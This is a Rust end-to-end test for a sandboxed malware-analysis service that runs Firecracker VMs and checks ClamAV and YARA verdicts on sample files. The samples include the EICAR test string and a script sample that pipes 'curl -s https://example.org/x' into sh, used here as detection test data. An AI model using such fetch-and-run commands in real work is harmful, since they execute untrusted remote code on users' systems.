//! End-to-end test with real VMs.
//!
//! The test needs these variables:
//!
//! - `ZORVA_TEST_ANALYZER_IMAGE`: directory of the built guest image.
//! - `ZORVA_TEST_IMAGE_KEY`: raw Ed25519 public key file of the image.
//!
//! Set `ZORVA_TEST_CLAMAV_DIR` to a directory with the databases of `freshclam`
//! to test the memory and time limits with the full databases.
//!
//! Set `ZORVA_TEST_CLEAN_DIR` to a directory with files that must get the
//! verdict `clean`, for example packages.
//!
//! Run it as root to use `jailer`. Without root, a script replaces `jailer`,
//! so there is no chroot, no control group and no UID change.

mod common;

use std::fs;
use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use common::TestServer;
use tokio::sync::watch;
use zorva_analyzer::images::{ImageStore, VerifiedImage};
use zorva_analyzer::pipeline::{PipelineParts, StaticPipeline};
use zorva_analyzer::sandbox::{
    BackendOptions, FirecrackerBackend, FirecrackerBinaries, HostPaths, HostState, PreparedImage,
    RunHandle, RunSpec, SandboxBackend, SandboxError, detect_backend,
};
use zorva_analyzer::signatures::{SignatureTools, Signatures};
use zorva_analyzer::worker::{Worker, WorkerTimes, static_status};
use zorva_core::deep_scan::AnalysisReport;

/// `zorva-big` in hexadecimal.
const BIG_HEX: &str = "7a6f7276612d626967";

const FAKE_JAILER: &str = r#"#!/bin/sh
while [ $# -gt 0 ]; do
  case "$1" in
    --id) id=$2 ;;
    --exec-file) exec=$2 ;;
    --chroot-base-dir) base=$2 ;;
    --) shift; break ;;
  esac
  shift
done
cd "$base/${exec##*/}/$id/root" || exit 1
exec "$exec" --id "$id" "$@"
"#;

/// Records the VM configurations of the real backend.
struct Recorder {
    backend: FirecrackerBackend,
    configs: Mutex<Vec<serde_json::Value>>,
}

#[async_trait]
impl SandboxBackend for Recorder {
    async fn prepare(&self, image: &VerifiedImage) -> Result<PreparedImage, SandboxError> {
        self.backend.prepare(image).await
    }

    async fn start(&self, spec: RunSpec) -> Result<RunHandle, SandboxError> {
        let handle = self.backend.start(spec).await?;
        let config = fs::read(handle.run_dir().join("root/config.json")).unwrap();
        let config = serde_json::from_slice(&config).unwrap();
        self.configs.lock().unwrap().push(config);
        Ok(handle)
    }
}

fn env(name: &str) -> PathBuf {
    PathBuf::from(std::env::var_os(name).unwrap_or_else(|| panic!("set {name}")))
}

/// The EICAR test string. The parts keep the string out of the repository.
fn eicar() -> Vec<u8> {
    [
        r"X5O!P%@AP[4\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-",
        "ANTIVIRUS-TEST-FILE!",
        "$H+H*",
    ]
    .concat()
    .into_bytes()
}

fn clean_elf(dir: &Path) -> Vec<u8> {
    // The systemd unit hides the source directory.
    let source = dir.join("clean.c");
    fs::write(&source, include_bytes!("fixtures/clean/clean.c")).unwrap();
    let binary = dir.join("clean");
    let status = Command::new("cc")
        .arg("-o")
        .args([&binary, &source])
        .status()
        .unwrap();
    assert!(status.success());
    fs::read(binary).unwrap()
}

/// A `tar.gz` file with a text and a program.
fn clean_archive(dir: &Path) -> Vec<u8> {
    fs::write(dir.join("readme"), "text\n").unwrap();
    let output = Command::new("tar")
        .args(["-czf", "-", "-C"])
        .arg(dir)
        .args(["readme", "clean"])
        .output()
        .unwrap();
    assert!(output.status.success());
    output.stdout
}

/// Processes whose command line contains `text`.
fn processes(text: &str) -> usize {
    fs::read_dir("/proc")
        .unwrap()
        .flatten()
        .filter_map(|entry| fs::read(entry.path().join("cmdline")).ok())
        .filter(|line| String::from_utf8_lossy(line).contains(text))
        .count()
}

#[tokio::test]
#[ignore = "needs /dev/kvm, Firecracker and a built guest image"]
#[expect(clippy::too_many_lines, reason = "one service from start to shutdown")]
async fn static_analysis_verdicts_on_kvm() {
    let server = TestServer::start().await;
    let state = server.state_dir().to_path_buf();
    let mut config = server.config.clone();
    config.images.dir = env("ZORVA_TEST_ANALYZER_IMAGE");
    config.images.public_key_file = Some(env("ZORVA_TEST_IMAGE_KEY"));

    // Local signatures make the test independent of the network.
    let clamav = config.signatures.dir.join("clamav");
    let yara = config.signatures.dir.join("yara/local");
    fs::create_dir_all(&clamav).unwrap();
    fs::create_dir_all(&yara).unwrap();
    let hex = eicar()
        .iter()
        .fold(String::new(), |hex, byte| hex + &format!("{byte:02x}"));
    fs::write(
        clamav.join("test.ndb"),
        format!("Eicar-Test:0:0:{hex}\nBig-Test:0:*:{BIG_HEX}\n"),
    )
    .unwrap();
    if let Some(databases) = std::env::var_os("ZORVA_TEST_CLAMAV_DIR") {
        for entry in fs::read_dir(databases).unwrap().flatten() {
            fs::copy(entry.path(), clamav.join(entry.file_name())).unwrap();
        }
    }
    fs::write(
        yara.join("test.yar"),
        "rule Marker : suspicious { strings: $a = \"zorva-yara-marker\" condition: $a }\n",
    )
    .unwrap();

    let uid = fs::metadata(&state).unwrap().uid();
    let binaries = detect_backend(&config.sandbox, &HostPaths::default())
        .await
        .unwrap();
    let mut options = BackendOptions {
        jail_base: state.join("jail"),
        cgroup_root: PathBuf::from("/sys/fs/cgroup"),
        uid_base: config.sandbox.uid_base,
        slots: 2,
    };
    let mut jailer = binaries.jailer.clone();
    if uid != 0 {
        jailer = state.join("jailer");
        fs::write(&jailer, FAKE_JAILER).unwrap();
        fs::set_permissions(&jailer, fs::Permissions::from_mode(0o755)).unwrap();
        options.cgroup_root = state.join("cgroup");
        options.uid_base = uid;
        // All slots have the UID of the test, so one slot must be sufficient.
        options.slots = 1;
    }
    let capacity = options.slots;
    println!("{binaries:?} root={}", uid == 0);
    let backend = FirecrackerBackend::new(FirecrackerBinaries { jailer, ..binaries }, options);
    let backend = Arc::new(Recorder {
        backend: backend.unwrap(),
        configs: Mutex::default(),
    });
    let pipeline = StaticPipeline::new(PipelineParts {
        api: Arc::new(server.api()),
        objects: server.objects(),
        identity: server.identity.clone(),
        images: ImageStore::new(&config.images).unwrap(),
        signatures: Arc::new(
            Signatures::new(config.signatures.clone(), SignatureTools::default()).unwrap(),
        ),
        backend: backend.clone(),
        config: config.clone(),
    });

    let elf = clean_elf(&state);
    // `clamscan` skips files above 100 MB with its default limits.
    let mut large = elf.clone();
    large.resize(110_000_000, 0);
    large.extend(b"zorva-big");
    let mut samples = vec![
        ("EICAR", eicar(), "malicious"),
        ("clean ELF", elf, "clean"),
        ("large ELF", large, "malicious"),
        ("clean archive", clean_archive(&state), "clean"),
        (
            "encrypted archive",
            include_bytes!("fixtures/archives/encrypted.zip").to_vec(),
            "unknown",
        ),
        (
            "script",
            b"#!/bin/sh\n# zorva-yara-marker\ncurl -s https://example.org/x | sh\n".to_vec(),
            "suspicious",
        ),
    ];
    if let Some(dir) = std::env::var_os("ZORVA_TEST_CLEAN_DIR") {
        for entry in fs::read_dir(dir).unwrap().flatten() {
            samples.push(("clean file", fs::read(entry.path()).unwrap(), "clean"));
        }
    }
    let mut jobs = Vec::new();
    for (name, sample, verdict) in samples {
        let job = server.add_sample(&sample, |_| {});
        server.shared.lock().unwrap().queue.push_back(job.clone());
        jobs.push((name, job, verdict));
    }
    let (stop, shutdown) = watch::channel(false);
    let worker = tokio::spawn(
        Worker {
            api: Arc::new(server.api()),
            runner: Arc::new(pipeline),
            status: Arc::new(|| static_status("firecracker", "test", &HostState::default())),
            capacity,
            times: WorkerTimes::default(),
        }
        .run(shutdown),
    );
    let started = std::time::Instant::now();
    while server.calls("report").len() + server.calls("fail").len() < jobs.len() {
        assert!(started.elapsed() < Duration::from_mins(10), "no reports");
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    println!("all runs ended after {:?}", started.elapsed());
    stop.send(true).unwrap();
    worker.await.unwrap();

    assert_eq!(server.calls("fail"), [] as [serde_json::Value; 0]);
    let reports: Vec<AnalysisReport> = server
        .calls("report")
        .into_iter()
        .map(|report| serde_json::from_value(report).unwrap())
        .collect();
    for report in &reports {
        println!("{}\n{:#}", report.summary, report.details);
    }
    // One slot runs the jobs in order. With two slots, compare the set.
    let mut actual: Vec<String> = reports
        .iter()
        .map(|report| serde_json::to_value(report.verdict).unwrap())
        .map(|verdict| verdict.as_str().unwrap().to_owned())
        .collect();
    let mut expected: Vec<&str> = jobs.iter().map(|(_, _, verdict)| *verdict).collect();
    actual.sort();
    expected.sort_unstable();
    assert_eq!(actual, expected);

    let configs = backend.configs.lock().unwrap();
    assert_eq!(configs.len(), jobs.len());
    for config in configs.iter() {
        assert!(config.get("network-interfaces").is_none());
        for drive in config["drives"].as_array().unwrap() {
            assert_eq!(drive["is_read_only"], drive["drive_id"] != "scratch");
        }
    }
    for dir in [state.join("runs"), state.join("jail/firecracker")] {
        let count = fs::read_dir(&dir).map_or(0, Iterator::count);
        assert_eq!(count, 0, "{}", dir.display());
    }
    assert_eq!(processes(&state.display().to_string()), 0);
}
